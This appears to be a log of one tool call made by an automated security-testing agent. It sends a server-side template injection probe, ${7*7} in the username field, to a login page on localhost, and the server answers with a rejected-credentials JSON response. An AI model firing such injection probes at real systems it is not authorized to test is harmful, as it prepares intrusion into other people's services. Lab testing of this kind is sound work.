# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6-2
- **Identifier**: ssti_multi_engine_payload_post
- **Call ID**: 3JTpILKGWHATI3PH1r35z5LUNeX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=${7*7}&password=x&role=employee
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (292 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 48

username=%24%7B7%2A7%7D&password=x&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 79ns, connect: 180.323µs, server: 5.600789ms, total: 16.415798ms
[info] response: HTTP/1.1 200 OK (body size: 113)
[info] request packet [size:292] saved to /home/djx/yakit-projects/temp/http-request-61987980.txt
[info] response packet [size:279] saved to /home/djx/yakit-projects/temp/http-response-1078438013.txt
[info] response packet (279 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:27:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
